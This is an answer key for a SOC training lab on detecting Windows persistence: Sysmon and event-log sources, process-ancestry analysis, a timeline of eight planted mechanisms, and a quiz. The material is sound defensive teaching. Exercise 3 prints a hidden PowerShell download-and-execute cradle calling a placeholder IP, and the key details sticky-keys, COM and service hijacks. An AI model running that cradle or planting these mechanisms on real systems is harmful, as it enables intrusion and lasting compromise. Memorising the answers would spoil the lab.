# Answers: Windows Persistence (detection)

Course: SOC-200, Module 06. Worked solutions for `lab/README.md`. Line references are to the two files in
`lab/samples/`. Track A (VM) answers match what the build script plants; the reasoning is identical, only
the names change (`SOC200M06_*`). Do the lab before reading this.

---

## Exercise 1 — Verify your visibility

| Store | Source that reveals a new entry | Blind if that source is off |
|-------|---------------------------------|------------------------------|
| Run/RunOnce, IFEO, COM, Winlogon | **Sysmon EID 13** (RegistryValueSet), **12** (CreateKey), **14** (rename), scoped to autorun paths | all registry-based persistence (T1547.001/.004, T1546.012/.015) |
| Startup folder | **Sysmon EID 11** (FileCreate) scoped to `\Start Menu\Programs\Startup\` | files dropped into Startup at logon |
| Scheduled task | **Security 4698** / **TaskScheduler/Operational 106** | all new tasks (T1053.005) |
| Service | **System 7045** (always on) / **Security 4697** (needs *Audit Security System Extension*) | new services (T1543.003) — but **not** modifications (see Ex.5) |
| WMI permanent subscription | **Sysmon EID 19/20/21** / **WMI-Activity/Operational 5861** | all WMI persistence (T1546.003) — the stealthiest store |

In `sysmon-persistence.xml` these map to the rule groups `reg-persist` (12/13/14 on Run/Services/IFEO/
InprocServer32/Winlogon), `startup-folder` (11), and `wmi-persist` (19/20/21). Reasoning: you alert on the
*store being written*, so each store needs its own live source; a store you do not log is free persistence.

## Exercise 2 — Baseline diff / newcomers

New entries (the burst, `sysmon-persistence.log` lines A–G plus the native-channel events):

- **(A)** HKCU Run `OneDriveSync` → encoded PowerShell — EID 13 @ 10:04:02
- **(B)** Startup `Teams.lnk` — EID 11 @ 10:04:40
- **(C)** Scheduled task `\MicrosoftEdgeUpdateTaskMachineCore` — Sysmon 1 (`schtasks`) @ 10:05:13 + Security 4698/106 @ 10:05:14
- **(D)** IFEO `Debugger` on `sethc.exe` → `cmd.exe` — EID 12/13 @ 10:06:00
- **(E)** Spooler `ImagePath` rewrite → `C:\Windows\Temp\spoolsvc.exe` — EID 13 @ 10:07:22
- **(F)** WMI subscription `SysPerfFilter`/`SysPerfConsumer` — EID 19/20/21 @ 10:08:05 + 5861
- **(G)** COM hijack HKCU `InprocServer32` → `%LocalAppData%\mscoree.dll` — EID 13 @ 10:09:15
- plus new service **`WindowsTelemetrySvc`** — System 7045 / Security 4697 @ 10:11:02

Correctly **excluded** as benign baseline: `AdobeAcrobatUpdate` (written by `msiexec.exe`),
`GoogleUpdateTaskMachineUA` (signed GoogleUpdate action, Chrome present), `WinDefend` service (signed
Defender platform installer via `services.exe`). They are legitimate installers writing the same stores —
presence is not the signal; **writer + target + newness** is.

## Exercise 3 — Read the action, not the name

**Task `\MicrosoftEdgeUpdateTaskMachineCore`** (Security 4698 XML):
- (a) real action: `powershell.exe -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://203.0.113.37/u')`, as SYSTEM (`<UserId>S-1-5-18</UserId>`, `HighestAvailable`), repeating every 15 minutes.
- (b) the name imitates a Microsoft Edge updater; names are attacker-chosen and worthless as evidence —
  the real Edge updater does not run a hidden download cradle.
- (c) **persistence, T1053.005** — a scheduled task re-launching a C2 download cradle on a 15-minute trigger.

**Service `WindowsTelemetrySvc`** (System 7045 / Security 4697): `ImagePath` = `%COMSPEC% /c powershell
-nop -w hidden -enc ...`, `StartType=auto`, `LocalSystem`. A legitimate service points at a signed binary,
not `cmd /c powershell -enc`. **Persistence, T1543.003.**

## Exercise 4 — Join the write to its writer

`OneDriveSync` (EID 13 @ 10:04:02) `Image` = `powershell.exe`, PID **7044**, `ProcessGuid={a1-7044}`.
Walk up:

```
PID 7044  powershell -nop -w hidden -c IEX(...)   IntegrityLevel=High   ParentImage=fodhelper.exe (PID 6990)
   └─ fodhelper.exe is the Module-05 UAC-bypass auto-elevator; its appearance as a PowerShell parent is
      itself the privesc tell. Above it sits the Module-04 foothold: PID 6700 powershell (ParentImage=WINWORD.EXE).
```

So `OneDriveSync` was written by the elevated foothold shell that traces back to Office → PowerShell →
fodhelper → High-integrity PowerShell. **Incident.** By contrast `AdobeAcrobatUpdate` (EID 13 @ 08:12:03)
`Image` = `msiexec.exe` (PID 3012) — a signed installer. **Benign.** Same store, same event ID, opposite
verdict: the **writer** (and its ancestry) is what separates them, which is why you always join the
registry write to its process via `ProcessGuid` and walk the tree up.

## Exercise 5 — The silent store

The **Spooler `ImagePath` rewrite** (EID 13 @ 10:07:22, `...\Services\Spooler\ImagePath` →
`C:\Windows\Temp\spoolsvc.exe`). It raises **no 7045/4697** because those events fire only when a service
is **newly installed**, not when an existing service's configuration is **modified**. This is a service
**hijack** (T1543.003) and is visible only as the **Sysmon EID 13 registry write** under
`...\CurrentControlSet\Services\*\ImagePath` (or `ServiceDll`). Lesson: native service-install auditing has
a modification blind spot that registry telemetry closes — and `sysmon-persistence.xml`'s `\Services\`
include rule is what makes it visible. (The log file calls this out explicitly in its NOTE block.)

## Exercise 6 — Dissect the WMI subscription

- **Filter** (EID 19, `SysPerfFilter`): WQL `__InstanceModificationEvent WITHIN 60 ... SystemUpTime >= 200
  AND < 320` → **trigger** = roughly 200–320 seconds after boot.
- **Consumer** (EID 20, `SysPerfConsumer`, `Type=Command Line`): **payload** = `powershell.exe -nop -w
  hidden -enc ...` — a `CommandLineEventConsumer` running encoded PowerShell.
- **Binding** (EID 21, `__FilterToConsumerBinding`): ties `SysPerfConsumer` ↔ `SysPerfFilter`. Back-stop:
  WMI-Activity/Operational **5861** @ 10:08:07.

Technique **T1546.003**. Stealth: it writes **nothing** into Run keys, the Startup folder, the Task
Scheduler store or the Service DB — it lives only in the WMI repository (`root\subscription`), runs as
SYSTEM, and survives reboot, so an analyst who only checks the "usual" autostart locations never sees it.

## Exercise 7 — Capstone timeline

| UTC | Store | Technique | Entry / action | Creator |
|-----|-------|-----------|----------------|---------|
| 10:04:02 | Run (HKCU) | T1547.001 | `OneDriveSync` → encoded PowerShell | PID 7044 powershell (High) |
| 10:04:40 | Startup folder | T1547.001 | `Teams.lnk` | PID 7044 powershell |
| 10:05:13–14 | Scheduled task | T1053.005 | `\MicrosoftEdgeUpdateTaskMachineCore` → 15-min download cradle, SYSTEM | schtasks ← PID 7044 |
| 10:06:00–01 | IFEO | T1546.012 | `Debugger` on `sethc.exe` → cmd (sticky-keys backdoor) | reg.exe (PID 7260) |
| 10:07:22 | Service (hijack) | T1543.003 | `Spooler` `ImagePath` → `\Temp\spoolsvc.exe` | PID 7044 powershell |
| 10:08:05–07 | WMI subscription | T1546.003 | `SysPerfFilter`/`SysPerfConsumer` → encoded PowerShell ~post-boot | WMI (jsmith) |
| 10:09:15 | COM hijack | T1546.015 | HKCU `InprocServer32` → `%LocalAppData%\mscoree.dll` | PID 7044 powershell |
| 10:11:02 | Service (new) | T1543.003 | `WindowsTelemetrySvc` auto-start → cmd/powershell `-enc` | 7045/4697, jsmith |
| 11:40:21 | Scheduled task (update) | T1053.005 | 4702: task action updated | jsmith |

**Distinct mechanisms:** **eight** (Run key, Startup folder, scheduled task, IFEO debugger, service
hijack, WMI subscription, COM hijack, new service) spanning all four ATT&CK families T1547/T1053/T1543/
T1546.

**Stealthiest:** the **WMI permanent subscription** (T1546.003) — it leaves nothing in any of the stores a
casual check covers; only Sysmon 19/20/21 or WMI-Activity 5861 reveal it. (The IFEO `sethc.exe` debugger is
a close second for "unexpected store" and is near-zero-false-positive.)

**Single most effective control:** **removing local administrator from the user.** Five of the eight
mechanisms — the new service, the service hijack, the WMI permanent subscription, the HKLM IFEO key and the
SYSTEM scheduled task — require admin. Without it the attacker is pushed into per-user, lower-stealth
techniques (HKCU Run, `%AppData%` Startup) that the detections in `content.md` cover well. A strong second
answer is **WDAC/AppLocker signed-binary enforcement**, which neutralises every mechanism's payload
regardless of which ASEP points at it; a third is **ASEP baselining with Autoruns**, which surfaces all
eight as diffs from the golden image.

---

## Self-check quiz

1. In one sentence, what two parts make up every persistence technique, and why does that guarantee a
   detectable artifact?
2. You see a Run key under `...\CurrentVersion\Run`. Why is its mere presence **not** an alert, and what
   three questions turn it into one?
3. Which Sysmon event IDs cover (a) a registry value set, (b) a WMI event consumer being created, (c) a
   file dropped in the Startup folder?
4. A service's `ImagePath` is changed to point at `C:\Windows\Temp\x.exe`. Which native events fire —
   7045? 4697? — and which telemetry actually catches it?
5. Name the three WMI objects of a permanent event subscription and the Sysmon EID for each.
6. Why do you read a scheduled task's `<Command>/<Arguments>` rather than trust its `TaskName`?
7. HKCU vs HKLM persistence: which needs local admin, and why does that matter for both the attacker and
   the defender?
8. What is an IFEO `Debugger` value, which technique ID is it, and why is it near-zero-false-positive?
9. Why is an Autoruns **baseline** the backbone of persistence detection rather than a nice-to-have?
10. Map each to its ATT&CK top-level technique: Run key, scheduled task, Windows service, WMI subscription.

### Quiz answers

1. A **trigger** (an OS event: boot/logon/time/WMI event/COM load) bound to a **payload reference**; the
   trigger only fires if the attacker **writes into a store Windows reads**, and that write is the artifact.
2. Hundreds of legitimate Run entries exist, so presence is noise. Turn it into signal with: **is it new**
   (baseline diff)? **who wrote it, from where** (Sysmon 13 `Image` + ancestry)? **is the target sane**
   (signed binary in `Program Files`/`System32` vs. interpreter/user-writable path/`-enc`)?
3. (a) **EID 13** (RegistryValueSet; 12 = key create, 14 = rename); (b) **EID 20** (WmiEventConsumer); (c)
   **EID 11** (FileCreate).
4. **Neither 7045 nor 4697** fires — those are for *new* service installs, not modifications. A
   **Sysmon EID 13** write on `...\Services\<name>\ImagePath` (or `ServiceDll`) catches the hijack.
5. **`__EventFilter`** (trigger) → EID 19; **`EventConsumer`** (payload, e.g. `CommandLineEventConsumer`) →
   EID 20; **`__FilterToConsumerBinding`** (glue) → EID 21.
6. The `TaskName` is attacker-controlled and routinely mimics Microsoft (e.g. "MicrosoftEdgeUpdateTask…").
   Only the **action** (the command it runs, in the 4698 XML) tells you what it actually does.
7. **HKLM** (and all-users Startup, services, WMI permanent subscriptions, SYSTEM tasks) needs **local
   admin**; **HKCU** and `%AppData%` Startup do not. Least privilege therefore removes most of the catalogue
   and forces the attacker into the lower-stealth per-user techniques defenders cover best.
8. A `Debugger` value under `...\Image File Execution Options\<target.exe>` makes Windows launch *your*
   binary whenever `<target.exe>` runs (classic `sethc.exe` sticky-keys backdoor). **T1546.012.** Almost no
   legitimate software sets it, so it is a direct, high-fidelity alert.
9. Persistence is a **change**; without a known-good snapshot you cannot answer "is this new?", so you
   either drown in the hundreds of benign ASEPs or miss the one plant. The baseline *is* the detector.
10. Run key → **T1547** (Boot/Logon Autostart); scheduled task → **T1053** (Scheduled Task/Job); Windows
    service → **T1543** (Create/Modify System Process); WMI subscription → **T1546** (Event-Triggered
    Execution, .003).
